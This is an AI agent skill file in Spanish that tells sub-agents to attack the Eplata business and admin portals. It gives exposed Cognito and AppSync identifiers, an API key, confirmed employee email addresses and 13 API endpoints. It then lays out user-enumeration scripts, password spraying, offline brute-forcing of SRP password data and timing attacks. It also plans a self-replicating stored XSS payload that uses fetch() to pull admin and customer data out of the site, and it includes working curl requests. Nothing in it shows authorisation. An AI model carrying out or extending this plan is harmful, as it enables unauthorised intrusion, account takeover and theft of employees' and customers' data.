---
name: eplata-deep-enum
description: Skill para delegacion en sub-agentes de enumeracion avanzada y ataque profundo contra Eplata (empresas.eplata.mx / adminarea51.eplata.mx). Incluye tecnicas hibridas de extraccion de usuarios admin/normales/moderadores, explotacion de errores Cognito y GraphQL confirmados. Usar cuando se pida enumerar usuarios, escalar ataques, o crear tecnicas hibridas contra Eplata.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: eplata-deep-enum
description: >-
  Skill para delegacion en sub-agentes de enumeracion avanzada y ataque profundo
  contra Eplata (empresas.eplata.mx / adminarea51.eplata.mx). Incluye tecnicas
  hibridas de extraccion de usuarios admin/normales/moderadores, explotacion de
  errores Cognito y GraphQL confirmados. Usar cuando se pida enumerar usuarios,
  escalar ataques, o crear tecnicas hibridas contra Eplata.
---

# Eplata Deep Enumeration & Attack Skill

## Contexto del target

- **Dominios:** `empresas.eplata.mx` (empresas), `adminarea51.eplata.mx` (panel admin)
- **Stack:** Next.js + AWS Cognito + AppSync GraphQL + API Gateway + S3
- **CRITICO:** Ambos portales comparten el MISMO Cognito User Pool y Client ID
- **Working dir:** `c:\xampp\htdocs\pentagi2\`

## Credenciales confirmadas (hardcoded en JS bundles)

```
User Pool ID:    us-east-1_VVLwbGcoy
Client ID:       2gdg4ab0mbnbv0hrjdlvjtqc8j
Identity Pool:   us-east-1:93ea6df1-eef4-471a-b866-4ceaf4d5a761
GraphQL:         https://6zganqiqxfh5rgdo4244xel5qi.appsync-api.us-east-1.amazonaws.com/graphql
API Key:         da2-p3fluyzvcvgfxkmlvka2gktgse
Cognito Endpoint: https://cognito-idp.us-east-1.amazonaws.com/
MFA:             OFF
Password Policy: min 8, sin complejidad
```

## Usuarios ya confirmados (NO re-escanear)

```
operaciones@eplata.mx     | sub=77af105c-... | FOUND
tesoreria@eplata.mx       | sub=d963810d-... | FOUND
contabilidad@eplata.mx    | sub=210b6beb-... | FOUND
fernando@eplata.mx        | sub=91f5291b-... | FOUND
sergio@eplata.mx          | sub=10fec96e-... | FOUND
diego@eplata.mx           | sub=3be21cfd-... | FOUND
daniel@eplata.mx          | sub=f3c453ae-... | FOUND
fatima@eplata.mx          | sub=4913bcfe-... | FOUND
dante@eplata.mx           | sub=d7bb0bcc-... | FOUND
alfredo@eplata.mx         | sub=0be5a05b-... | FOUND
rogelio@eplata.mx         | sub=b5d9fe23-... | FOUND
administracion@eplata.mx  |                  | RESET_REQUIRED
```

## Limitaciones del entorno (CRITICAS)

1. **Python `http.client` / `urllib` NO funciona** para HTTPS a AWS (posible proxy). Solo `curl.exe` vía `subprocess` es viable.
2. **AWS rate limit:** ~5 req/s sostenible. Con >8 req/s aparece `TooManyRequestsException`. A veces `ForbiddenException` por WAF.
3. **Temp files:** Cada curl necesita payload en archivo temporal. Usar pool de archivos reutilizables (no crear/borrar por cada request).

---

## TAREA 1: Sub-agente de Refactorizacion y Enumeracion Avanzada

### Objetivo
Crear un script unificado `eplata_ultimate_enum.py` que combine y supere los scripts existentes.

### Scripts base a refactorizar
- `eplata_cognito_enum.py` (basico, funciona)
- `eplata_enum_curl.py` (optimizado con pool de temp files, confirmado funcional)
- `eplata_credential_attack.py` (SRP completo para password spray)

### Requisitos del nuevo script

1. **Multi-vector enum** - No solo `USER_SRP_AUTH`. Combinar:
   - `InitiateAuth` con `USER_SRP_AUTH` (vector principal confirmado)
   - `ForgotPassword` como vector secundario (devuelve `NotAuthorizedException: Contact administrator to reset password` para TODOS, pero monitorear cambios de timing o respuesta)
   - `ConfirmForgotPassword` con code falso para provocar errores diferenciales
   - `GetUser` con token fabricado para extraer info adicional
   - `ListUsers` via AdminQueries API (si se obtiene token)
   - `SignUp` probe (devuelve `SignUp is not permitted` pero puede variar por email)

2. **Timing attack** - Medir tiempo de respuesta con precision. Usuarios existentes vs inexistentes pueden tener deltas de ms distintos incluso cuando el mensaje es igual.

3. **Deteccion de roles** - Extraer info adicional de cada usuario encontrado:
   - `PASSWORD_VERIFIER`: usuario activo normal
   - `PasswordResetRequiredException`: cuenta admin bloqueada/nueva
   - `NotAuthorizedException` con msg "User is disabled": cuenta deshabilitada
   - `UserNotConfirmedException`: cuenta sin confirmar
   - Extraer UUID, SALT, SRP_B de PASSWORD_VERIFIER para fingerprinting

4. **Generador inteligente de emails** integrado:
   - Modo `--domain eplata.mx` para generar combinaciones automaticas
   - Nombres mexicanos (100+) + apellidos (60+) + roles empresariales (80+)
   - Patrones: `nombre@`, `nombre.apellido@`, `n.apellido@`, `rol@`
   - Excluir usuarios ya encontrados
   - Priorizar: roles primero, luego nombres, luego combinaciones

5. **Rate limit adaptativo**:
   - Empezar a 5 req/s
   - Si TooManyRequests: backoff exponencial y bajar rate
   - Si ForbiddenException: pausa larga (30s) y reintentar
   - Guardar progreso para resume con `--skip N`

6. **Output incremental**:
   - CSV en tiempo real (flush cada 25 registros)
   - Archivo `_FOUND.txt` separado con solo positivos
   - JSON resumen al finalizar
   - Progress bar con: %, velocidad, ETA, encontrados, errores, rate limits

7. **Modo password spray integrado** (`--spray`):
   - Contra usuarios encontrados, probar passwords comunes
   - Implementacion SRP completa (USER_PASSWORD_AUTH no habilitado)
   - Passwords contextuales: Eplata2024-2026, Tulum123, departamento+numeros

### Arquitectura tecnica

```python
# Solo curl.exe via subprocess (urllib NO funciona en este entorno)
# Pool de temp files reutilizables (Queue)
# ThreadPoolExecutor con callback on_done
# Adaptive rate limiter: baja rate si detecta throttling
# Resume: --skip N para continuar desde donde se quedo
```

### Comando de prueba para validar
```bash
python eplata_ultimate_enum.py -e test@eplata.mx
python eplata_ultimate_enum.py --domain eplata.mx --roles-only -t 8 -o test_roles.csv
python eplata_ultimate_enum.py -f wordlist.txt -t 8 -r 5 -o results.csv
python eplata_ultimate_enum.py --spray --users found.txt -t 2
```

---

## TAREA 2: Sub-agente de Analisis de Errores y Tecnicas Hibridas

### Objetivo
Analizar los errores y respuestas diferenciales ya encontrados, y disenar tecnicas de ataque no convencionales.

### Errores confirmados para explotar

| Error/Respuesta | Cuando | Que revela |
|---|---|---|
| `PASSWORD_VERIFIER` + UUID + SALT | `InitiateAuth` con email existente | Confirma existencia + UUID + SALT para SRP offline |
| `UserNotFoundException` | `InitiateAuth` con email inexistente | Confirma no-existencia |
| `PasswordResetRequiredException` | `InitiateAuth` con cuenta en reset | Cuenta existe + estado de reset |
| `NotAuthorizedException: Contact admin` | `ForgotPassword` para todos | Respuesta uniforme (timing?) |
| `SignUp is not permitted` | `SignUp` | Pool cerrado, pero respuesta podria variar |
| `ForbiddenException` | Exceso de requests | WAF/rate limit |
| `TooManyRequestsException` | Rate limit de Cognito | Throttling |
| `createAnonymousMessage` OK | GraphQL sin auth | Write a DB produccion sin auth |
| `Unauthorized` | Todas las demas queries/mutations | Requiere Cognito token |

### Tecnicas hibridas a desarrollar

1. **SRP Parameter Harvesting**:
   - De cada `PASSWORD_VERIFIER` extraemos UUID, SALT, SRP_B
   - Con SALT + SRP_B se puede intentar offline brute-force del password
   - Crear script que haga el SRP handshake completo contra cada usuario con passwords comunes

2. **GraphQL + Cognito Cross-Attack**:
   - Si obtenemos token (via XSS stored o credential stuffing):
     * `listAccountAdmins` -> emails de TODOS los admins
     * `listAccountOperators` -> emails de operadores
     * `listAccountAuthorizers` -> emails de autorizadores
     * `listProspects` -> emails de prospectos
     * `listCustomers` -> emails de clientes
   - Esos emails alimentan nueva ronda de enumeracion

3. **Timing-based Blind Enum**:
   - Medir con precision `time.perf_counter()` antes/despues de cada request
   - Cognito puede tener timing diferencial en `ForgotPassword` o `SignUp`
   - Requiere multiples muestras por email para estadistica

4. **XSS-to-Full-Dump Chain**:
   - El XSS stored via `createAnonymousMessage` esta CONFIRMADO
   - Mejorar payload: no solo robar tokens, tambien ejecutar queries GraphQL
   - Payload que haga `fetch()` al GraphQL con el token del admin y exfiltre:
     * `listAccountAdmins`, `listCustomers`, `listTransactions`
   - Payload auto-replicante que cree mas `AnonymousMessage` con XSS

5. **Cognito API surface completa**:
   - Probar: `DescribeUserPool`, `ListUserPools`, `AdminListUsers`
   - Con Identity Pool credentials (guest disabled pero verificar errores)
   - `GetId` + `GetCredentialsForIdentity` con token fabricado

6. **REST API Fuzzing** (13 endpoints descubiertos):
   - Probar cada endpoint con diferentes paths: `/users`, `/admin`, `/health`, `/docs`
   - Headers: `Authorization: Bearer <fabricated>`, `x-api-key: <known>`
   - Buscar endpoints sin auth (como el GraphQL tuvo `createAnonymousMessage`)

### Script de ataque profundo: `eplata_deep_attack.py`

Debe incluir:
- `--harvest`: Recolectar SRP params de todos los usuarios conocidos
- `--timing`: Blind timing enum via ForgotPassword
- `--xss-dump`: Generar payload XSS que extraiga datos automaticamente
- `--fuzz-apis`: Fuzzing de los 13 REST API endpoints
- `--full-chain`: Ejecutar la cadena completa automaticamente

### Validacion
Cada tecnica debe probarse y reportar si funciona o no. No asumir que funciona sin confirmacion de output real.

---

## Delegacion en Sub-agentes

Cuando se invoque este skill, lanzar **2 sub-agentes en paralelo**:

### Sub-agente 1: Refactorizacion
```
Prompt: "Lee el skill en [path]. Ejecuta TAREA 1: crear eplata_ultimate_enum.py
en c:\xampp\htdocs\pentagi2\. Valida con una prueba contra test@eplata.mx y
operaciones@eplata.mx. Reporta resultados."
```

### Sub-agente 2: Tecnicas hibridas
```
Prompt: "Lee el skill en [path]. Ejecuta TAREA 2: crear eplata_deep_attack.py
en c:\xampp\htdocs\pentagi2\. Prueba cada tecnica y reporta cuales funcionan."
```

### Integracion post-agentes
1. Verificar que ambos scripts se crearon y funcionan
2. Ejecutar enum con el script refactorizado
3. Ejecutar ataques profundos con el script de tecnicas hibridas
4. Consolidar hallazgos nuevos en `eplata_recon_report.md`

---

## Reference: `reference.md`

# Referencia Tecnica - Eplata Deep Enum

## Cognito API Actions probadas

### Funciona (confirmado)
```
InitiateAuth (USER_SRP_AUTH) -> PASSWORD_VERIFIER | UserNotFoundException | PasswordResetRequired
ForgotPassword -> NotAuthorizedException (uniforme para todos)
SignUp -> NotAuthorizedException: SignUp is not permitted
```

### Estructura de request curl.exe (UNICO metodo funcional)
```bash
curl.exe -s -m 10 -X POST "https://cognito-idp.us-east-1.amazonaws.com/" \
  -H "Content-Type: application/x-amz-json-1.1" \
  -H "X-Amz-Target: AWSCognitoIdentityProviderService.InitiateAuth" \
  --data-binary @payload.json
```

### Payload InitiateAuth (SRP)
```json
{
  "AuthFlow": "USER_SRP_AUTH",
  "ClientId": "2gdg4ab0mbnbv0hrjdlvjtqc8j",
  "AuthParameters": {
    "USERNAME": "email@domain.com",
    "SRP_A": "<512 chars hex>"
  }
}
```

### Respuesta usuario EXISTE
```json
{
  "ChallengeName": "PASSWORD_VERIFIER",
  "ChallengeParameters": {
    "SALT": "hex32chars",
    "SRP_B": "hex512chars",
    "SECRET_BLOCK": "base64...",
    "USER_ID_FOR_SRP": "uuid-del-usuario",
    "USERNAME": "uuid-del-usuario"
  }
}
```

### Respuesta usuario NO EXISTE
```json
{
  "__type": "UserNotFoundException",
  "message": "User does not exist."
}
```

### Respuesta password reset requerido
```json
{
  "__type": "PasswordResetRequiredException",
  "message": "Password reset required for the user"
}
```

## GraphQL confirmado

### createAnonymousMessage (SIN AUTH - solo API Key)
```bash
curl.exe -s -X POST "https://6zganqiqxfh5rgdo4244xel5qi.appsync-api.us-east-1.amazonaws.com/graphql" \
  -H "x-api-key: da2-p3fluyzvcvgfxkmlvka2gktgse" \
  -H "Content-Type: application/json" \
  --data-binary @payload.json
```

### Introspection (SIN AUTH - solo API Key)
Devuelve schema completo de 84KB con 24 entidades y ~80 mutations.

## 13 REST API Endpoints
```
AdminQueries:          https://iotss6hgq6.execute-api.us-east-1.amazonaws.com/prod
CardUserApi:           https://o3sao3qykg.execute-api.us-east-1.amazonaws.com/prod
EplataCustomerApi:     https://hr9rmiodz9.execute-api.us-east-1.amazonaws.com/prod
EplataDockApi:         https://6wufyt54bd.execute-api.us-east-1.amazonaws.com/prod
EplataInternalApi:     https://j1690jp4mh.execute-api.us-east-1.amazonaws.com/prod
EplataOpmApi:          https://90da6nbqp6.execute-api.us-east-1.amazonaws.com/prod
EplataProspectApi:     https://phzyn8jc45.execute-api.us-east-1.amazonaws.com/prod
EplataPublicApi:       https://o45mdsyscj.execute-api.us-east-1.amazonaws.com/prod
EplataStatementApi:    https://6tfdxz66id.execute-api.us-east-1.amazonaws.com/prod
EplataStpApi:          https://707cz0kvm6.execute-api.us-east-1.amazonaws.com/prod
EplataTransactionApi:  https://cvtnzwycf9.execute-api.us-east-1.amazonaws.com/prod
PushNotificationApi:   https://dldkh1x1mj.execute-api.us-east-1.amazonaws.com/prod
TransactionReceiptApi: https://n2wltvoe05.execute-api.us-east-1.amazonaws.com/prod
```
Todos devuelven "Missing Authentication Token" sin auth.

## SRP Completo (para password spray)

La implementacion SRP completa esta en `eplata_credential_attack.py` funcion `try_srp_auth_full()`.
Pasos:
1. `InitiateAuth(USER_SRP_AUTH)` con A = g^a mod N
2. Recibir SALT, SRP_B, SECRET_BLOCK, USER_ID
3. Calcular: u, x (hash de pool+user+password), S, hkdf_key
4. Firmar: HMAC-SHA256 del mensaje con hkdf_key
5. `RespondToAuthChallenge(PASSWORD_VERIFIER)` con firma
6. Si password correcta: recibir idToken, accessToken, refreshToken

## Pool de temp files (patron confirmado)
```python
from queue import Queue
tmpfile_pool = Queue()

# Pre-crear al inicio
for i in range(threads + 2):
    fd, path = tempfile.mkstemp(suffix=".json", prefix="enum_")
    os.close(fd)
    tmpfile_pool.put(path)

# En cada request: get -> write -> curl -> return
tmpf = tmpfile_pool.get()
# ... usar ...
tmpfile_pool.put(tmpf)
```
